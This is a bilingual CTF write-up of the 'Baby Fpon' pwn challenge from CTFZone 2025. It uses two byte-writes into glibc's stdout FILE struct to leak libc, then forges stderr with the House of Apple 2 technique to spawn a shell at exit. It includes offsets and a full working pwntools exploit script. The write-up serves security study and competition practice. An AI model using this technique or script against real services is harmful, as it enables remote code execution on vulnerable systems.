# Baby Fpon — CTFZone 2025 (Quals) Writeup

## 题目信息 / Challenge Info
- 比赛 / Competition: CTFZone 2025 Quals
- 类别 / Category: pwn
- 描述 / Description: "Pwners insanity check." A small PIE x86-64 ELF served over TCP via `socat` on port 1337.
- 目标 / Goal: Read `/flag.txt` on the remote.
- 难点 / Constraints: Binary only imports `read`/`printf`/`puts`/`scanf`/`setvbuf` (no `system`/`execve`/`write`). No libc pointer is printed. PIE + Full-ish RELRO + Canary + NX.
- 名字含义 / Name: "fpon" = **F**ile *P**ointer* (FILE\*) pwn — the whole challenge is about corrupting the libc `stdout` FILE structure.

> 环境 / Env note: The **original** challenge shipped on **Ubuntu 24.04 / glibc 2.40**. The reconstructed target in this dataset uses `ubuntu:22.04` (glibc 2.35). The technique below is **glibc-version-independent** (House of Apple 2 works on every glibc ≥ 2.24, including 2.35 and 2.40); only the numeric offsets change. Always recompute offsets with `pwntools` against the actual `libc.so.6` of the target (see §"Offsets").

---

## 1. Binary Analysis / 逆向

`fpon` is a tiny not-stripped PIE ELF. The interesting function is `main`:

```c
// decompiled main (fpon:0x12e4)
int main() {
    FILE *fp = stdout;                 // fp = _IO_2_1_stdout_ (== _bss_start in this build)
    uint8_t off1 = get_user_uint8("Offset: ");   // reads %hhu
    uint8_t val1 = get_user_uint8("Byte: ");
    *((uint8_t *)fp + off1) = val1;    // PRIMITIVE 1: *(stdout + off1) = val1

    uint8_t off2 = get_user_uint8("Offset: ");
    uint8_t val2 = get_user_uint8("Byte: ");
    *((uint8_t *)fp + off2) = val2;    // PRIMITIVE 2: *(stdout + off2) = val2

    void *addr = (void *)get_user_uint64("Address: ");  // reads %llu
    printf("Content: ");               // <-- triggers a stdout flush (the leak)
    read(0, addr, 0x1000);             // PRIMITIVE 3: arbitrary write of up to 0x1000 bytes
    puts("That's all");                // <-- writes to stdout, then main returns -> exit()
    return 0;
}
```

So we have **three primitives**:

| # | Primitive | Reach |
|---|-----------|-------|
| 1 | `*(stdout_FILE + off) = byte`, `off` ∈ [0,255], `byte` ∈ [0,255] | any single byte in the first 256 bytes of `_IO_2_1_stdout_` |
| 2 | a second single-byte write to the same region | (same) |
| 3 | `read(0, user_addr, 0x1000)` after `printf("Content: ")` | arbitrary write of up to 0x1000 bytes to any (writable) address we choose |

After primitive 3 the program does `puts("That's all")` and **returns from `main`** → libc `__libc_start_main` calls `exit()` → `_IO_flush_all_lockp()` walks the `_IO_list_all` chain and calls `_IO_OVERFLOW(fp)` on every stream whose `_IO_write_ptr > _IO_write_base`. This exit-time flush is our **FSOP trigger**.

The whole game: use the two byte-writes to **leak libc** through stdout, then use primitive 3 to **forge a fake stderr FILE struct** that turns that exit-time `_IO_OVERFLOW` into `system("…sh…")`. This is **House of Apple 2**.

### `_IO_FILE` layout (glibc, 64-bit) — the offsets that matter

```
0x00  int      _flags
0x08  char*    _IO_read_ptr
0x10  char*    _IO_read_end
0x18  char*    _IO_read_base
0x20  char*    _IO_write_base      <-- primitive 1 target
0x28  char*    _IO_write_ptr
0x30  char*    _IO_write_end
0x38  char*    _IO_buf_base
0x40  char*    _IO_buf_end
0x68  FILE*    _chain              <-- doubles as fake _wide_vtable->__doallocate
0x70  int      _fileno
0x83  char     _shortbuf[1]        <-- &_shortbuf is the value stored in write_ptr/buf_base/...
0xa0  wide*    _wide_data
0xc0  int      _mode               <-- (and bytes 0xc0..0xc7 hold p64(stderr))
0xd8  vtable*  vtable
```

---

## 2. Exploitation Strategy / 解题思路

```
Phase A (leak):  2 byte-writes on stdout  -> printf("Content: ") flushes & leaks libc ptrs
Phase B (write): read(0, &_IO_2_1_stderr_, 0x1000)  -> forge a House-of-Apple-2 stderr
Phase C (fire):  main returns -> exit() -> _IO_flush_all_lockp -> _IO_OVERFLOW(stderr)
                 -> _IO_wfile_overflow -> _IO_wdoallocbuf
                 -> (*fake_wide_vtable->__doallocate)(stderr) == system(stderr)
                 -> stderr starts with "\xf5\xf7\xff\xff;sh\0"  ->  sh runs
Phase D (flag):  cat /flag.txt
```

Why stderr and not stdout? stdout is already corrupted by the leak and is used for output; stderr is still a clean member of the `_IO_list_all` chain and is flushed at `exit()` together with the others, so overwriting it gives us a reliable FSOP gadget without breaking our I/O.

---

## 3. Step-by-step / 详细步骤

### Step 1 — Leak libc by partially overwriting `_IO_write_base`

After `setvbuf(stdout, NULL, _IONBF, 0)` (in `setup`), stdout is unbuffered and all of `_IO_write_base/_IO_write_ptr/_IO_write_end/_IO_buf_base/_IO_buf_end` point to `&_shortbuf` (= `stdout + 0x83`); they are all **equal**, so nothing is normally flushed.

* **Byte-write #1:** `off = 0x20`, `val = 0x00`
  → sets the **low byte of `_IO_write_base`** to `0`, so `_IO_write_base` now points ~0x80 bytes *before* `_IO_write_ptr`. Now `_IO_write_ptr > _IO_write_base`, i.e. the stream "has pending data".

* **Byte-write #2:** `off = 0x01`, `val = 0x18`
  → rewrites the second byte of `_flags` so that the effective flags become `0xfbad1800`-ish. `0xfbad1800` is the classic leak flag combination (`_IO_MAGIC | _IO_CURRENTLY_PUTTING | _IO_IS_APPENDING`) that makes `_IO_do_write` happily write out `[write_base, write_ptr)` without lseek/short-circuit. (The blog author phrases it as "把 fp 改成 0xfbad1800，最关键的是动 0x18 那个位置" — i.e. the second flags byte.)

* `printf("Content: ")` then calls `_IO_new_file_xsputn`, sees the "pending" region, and **flushes the bytes between `_IO_write_base` and `_IO_write_ptr`** to fd 1 **before** printing `Content: `. Those bytes are a slice of the stdout FILE struct (and the libc `.data` around it) and contain several libc pointers: `&_shortbuf` (appears in `_IO_write_ptr`/`_IO_write_end`/`_IO_buf_base`/`_IO_buf_end`), `_chain` (points at the neighbouring `_IO_2_1_stdin_`/`_IO_2_1_stderr_`), etc.

**Parsing the leak (robust, version-independent recipe):**
1. `recvuntil(b"Content: ")` — everything before it is the leak.
2. Scan the leak for 6-byte little-endian values whose top byte is `0x7f` (libc pointers).
3. The value that appears multiple times is `&_shortbuf` = `libc_base + _IO_2_1_stdout_ + 0x83`.
4. `libc_base = that_value - elf.sym['_IO_2_1_stdout_'] - 0x83`.

(The original author's glibc-2.40 binary just did `libc_base = u64(recvn(6).ljust(8,b'\0')) - 0x212644` because the first leaked qword there was already the right pointer; the scanning approach above is the portable version.)

### Step 2 — Forge a House-of-Apple-2 stderr with primitive 3

Now feed `Address: <&_IO_2_1_stderr_>` and send 0x1000-ish bytes that rewrite stderr into:

| stderr offset | field | value | meaning |
|---|---|---|---|
| 0x00 | `_flags` | `0xfffff7f5` | byte0 `0xf5` has bit3 (`_IO_NO_WRITING`=8) **clear** → `_IO_wfile_overflow` proceeds; also chosen so that the 8-byte string at stderr is `\xf5\xf7\xff\xff;sh\0` |
| 0x04 | pad | `";sh\0"` | makes `system(stderr)` execute `;sh` → spawns a shell |
| 0x20 | `_IO_write_base` | `0` | ptr(0x28)=1 > base(0x20)=0 → `_IO_flush_all_lockp` will `_IO_OVERFLOW` stderr |
| 0x28 | `_IO_write_ptr` | `1` | (same) |
| 0x68 | `_chain` | `system` | **also** serves as fake `_wide_vtable->__doallocate` (see below) |
| 0xa0 | `_wide_data` | `stderr - 0x20` | fake wide-data pointer |
| 0xc0 | `_mode` (+pad) | `stderr` (8 bytes) | so that `_wide_data + 0xe0` (=`_wide_vtable`) lands at `stderr + 0xc0` and reads back `stderr` |
| 0xd8 | `vtable` | `_IO_wfile_jumps` | within the legal `__libc_IO_vtables` region → bypasses the vtable-range check |

The trick that makes this payload so compact: **the forged stderr struct is reused as the fake `_wide_vtable`**.

* `_wide_data = stderr - 0x20`  ⇒  `_wide_data->_wide_vtable` (at `_IO_wide_data + 0xe0`) = `stderr - 0x20 + 0xe0` = `stderr + 0xc0`. At `stderr + 0xc0` we placed `p64(stderr)`, so `_wide_vtable = stderr`.
* Inside a `_IO_jump_t`, `__doallocate` sits at offset `0x68`. So `_wide_vtable->__doallocate` = `*(stderr + 0x68)` = the `_chain` field = `system`. ✓
* `_IO_wdoallocbuf` calls `(*__doallocate)(fp)` with `fp = &stderr`, i.e. `system(stderr)`. `stderr`'s first 8 bytes are `"\xf5\xf7\xff\xff;sh"`, so `/bin/sh -c "\xf5\xf7\xff\xff;sh"` errors on the garbage then executes `sh`. ✓

### Step 3 — Trigger

`puts("That's all")` writes to (corrupted) stdout — fine, it just outputs normally. Then `main` returns → `exit()` → `_IO_flush_all_lockp` walks the chain, finds stderr with `_IO_write_ptr(1) > _IO_write_base(0)`, and dispatches:

```
_IO_OVERFLOW(stderr)
  -> vtable->__overflow = _IO_wfile_overflow(stderr)        [vtable = _IO_wfile_jumps]
     -> _IO_wdoallocbuf(stderr)
        -> (*stderr->_wide_data->_wide_vtable->__doallocate)(stderr)
           == (* (stderr+0x68) )(stderr)
           == system(stderr)
           == system("\xf5\xf7\xff\xff;sh")  ->  sh
```

You now have a shell.

### Step 4 — Get the flag

```sh
cat /flag.txt
```

The flag is of the form `flag{***REDACTED***}` (redacted). Submit it to the flag checker.

---

## 4. Offsets / 偏移说明

These are the values for the **original Ubuntu 24.04 / glibc 2.40** target (from the reference solve):

```
leak_ptr        - 0x212644  == libc_base        # the leaked qword minus this == libc_base
_IO_2_1_stderr_ == libc_base + 0x2124e0
_IO_wfile_jumps == libc.sym['_IO_wfile_jumps']
system          == libc.sym['system']
```

For the **reconstructed `ubuntu:22.04` (glibc 2.35)** target in this dataset the three `0x212...` constants differ. Do **not** hard-code them — load the target's `libc.so.6` into pwntools and use:

```python
libc = ELF("./libc.so.6")                     # the libc from the target container
stdout_off   = libc.sym['_IO_2_1_stdout_']
stderr_addr  = libc_base + libc.sym['_IO_2_1_stderr_']
wfile_jumps  = libc_base + libc.sym['_IO_wfile_jumps']
system_addr  = libc_base + libc.sym['system']
# leak: libc_base = leaked_shortbuf_ptr - stdout_off - 0x83
```

Grab the target libc either by `docker cp <target>:/lib/x86_64-linux-gnu/libc.so.6 .` or by leaking enough bytes to fingerprint it (e.g. with `pwntools libcdb`).

---

## 5. Full exploit (reference) / 完整 EXP

This is the proven solve from the CTFZone writeup, cleaned up and made offset-portable. It targets the original glibc-2.40 binary; swap the offsets (or use the `libc.sym` lookups shown) for the glibc-2.35 reconstructed target.

```python
from pwn import *

context(arch='amd64', os='linux')

# p = remote("baby_fpon.tasks.ctf.ad", 32176)
p = process("./fpon")
libc = ELF("./libc.so.6")

def sela(a, b): p.sendlineafter(a, b)

# ---- Step 1: two byte-writes on stdout to set up the leak ----
sela(b"Offset: ", str(0x20).encode())   # _IO_write_base low byte
sela(b"Byte: ",   str(0x00).encode())   #   -> 0x00
sela(b"Offset: ", str(0x01).encode())   # _flags second byte
sela(b"Byte: ",   str(0x18).encode())   #   -> 0x18  (flags -> ~0xfbad1800)

# ---- Receive the leak flushed by printf("Content: ") ----
leak = p.recvuntil(b"Content: ")
# Find a 6-byte libc pointer (the shortbuf pointer appears several times).
# Original glibc-2.40 shortcut: the first leaked qword is already the one we want.
libc_base = u64(p.recv(6).ljust(8, b'\x00')) - 0x212644
log.info("libc_base = %#x", libc_base)

stderr_addr   = libc_base + 0x2124e0                       # libc.sym['_IO_2_1_stderr_']
io_wfile_jmps = libc_base + libc.sym['_IO_wfile_jumps']
sys_addr      = libc_base + libc.sym['system']

# ---- Step 2: forge House-of-Apple-2 stderr ----
p.sendline(str(stderr_addr).encode())                      # Address:

payload  = p32(0xfffff7f5) + b";sh\x00" + p64(0)           # 0x00 _flags + pad  (system(stderr) -> ";sh")
payload += p64(0)*2                                        # 0x10 _IO_read_end/base
payload += p64(0) + p64(1)                                 # 0x20 _IO_write_base=0, _IO_write_ptr=1
payload += b"\x00"*0x38 + p64(sys_addr)                    # 0x30 ... + 0x68 _chain = system
payload += b"\x00"*0x30 + p64(stderr_addr - 0x20)          # 0x70 ... + 0xa0 _wide_data = stderr-0x20
payload += b"\x00"*0x18 + p64(stderr_addr) + p64(0) + p64(0)   # 0xa8 ... + 0xc0 _mode(+pad) = stderr
payload += p64(io_wfile_jmps)                              # 0xd8 vtable = _IO_wfile_jumps
p.send(payload)                                            # read(0, stderr, 0x1000)

# ---- Step 3: main returns -> exit -> _IO_flush_all_lockp -> system(stderr) ----
p.recvuntil(b"That's all")
p.interactive()                                            # sh spawned -> cat /flag.txt
```

After `interactive()`, run `cat /flag.txt` and submit the flag (format `flag{***REDACTED***}`, redacted here).

---

## 6. Key takeaways / 关键点

* **fpon = FILE-pointer pwn.** Two byte-writes into the `stdout` FILE struct + one arbitrary `read` is enough to beat a no-leak, no-`system` binary.
* The **stdout partial-overwrite leak** (`_IO_write_base` low byte → `0x00`, flags → `0xfbad1800`) is the standard trick to turn any subsequent `printf`/`puts` into a libc leak.
* With libc in hand, the arbitrary `read(0, addr, 0x1000)` becomes a **full-struct overwrite of stderr**, and `main`'s return → `exit()` → `_IO_flush_all_lockp` is the **FSOP trigger** — no stack pivot, no ROP, no `__free_hook` (which doesn't exist in glibc ≥ 2.34).
* **House of Apple 2** (`vtable = _IO_wfile_jumps` → `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `*_wide_vtable->__doallocate`) survives the glibc ≥ 2.24 vtable-range check. The payload here is elegant because the forged stderr **is itself the fake wide vtable**: `_wide_data = stderr-0x20` makes `_wide_vtable` land at `stderr+0xc0` (=`stderr`), so `__doallocate` at `vtable+0x68` reuses the `_chain` slot holding `system`.
* `_flags = 0xfffff7f5` is chosen so byte 0 has `_IO_NO_WRITING` (bit 3) clear **and** the 8-byte prefix `\xf5\xf7\xff\xff;sh\0` makes `system(fp)` execute `sh` after the `;` separator.